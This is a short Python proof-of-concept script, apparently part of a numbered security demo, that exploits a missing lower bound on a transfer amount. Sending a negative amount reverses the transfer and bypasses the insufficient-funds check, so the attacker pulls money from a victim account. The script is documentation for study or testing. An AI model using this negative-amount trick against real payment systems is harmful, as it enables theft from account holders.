#!/usr/bin/env python3
"""FLAW: amount is an unbounded int, so a negative amount inverts the transfer
direction and sails past the `balance < amount` check - a pull request from any account."""
from _common import banner, register, balance, transfer, verdict

banner("02 - Negative amount inverts direction and bypasses the funds check",
       "amount: int has no lower bound; `src['balance'] < amount` is false for every negative amount")

attacker, atk_h = register("attacker")
victim, vic_h = register("victim")

v0, a0 = balance(victim, atk_h), balance(attacker, atk_h)
print(f"\n  attacker account {attacker}: {a0}")
print(f"  victim   account {victim}: {v0}")

# Attacker is the *source*, so even a correct ownership check would allow this.
steal = 10 ** 6
print(f"\n  POST /transfers  source={attacker} (ours) dest={victim} amount=-{steal}")
print(f"  check: {a0} < -{steal}  -> False, so 'insufficient funds' never fires")
r = transfer(attacker, victim, -steal, atk_h)
print(f"  -> HTTP {r.status_code} {r.text.strip()}")

v1, a1 = balance(victim, atk_h), balance(attacker, atk_h)
print(f"\n  attacker account {attacker}: {a0} -> {a1}  (+{a1 - a0})")
print(f"  victim   account {victim}: {v0} -> {v1}  ({v1 - v0})")

verdict(r.status_code == 200 and a1 == a0 + steal and v1 == v0 - steal,
        f"pulled {steal} out of account {victim} while holding only the attacker's token; "
        f"victim driven to {v1}")
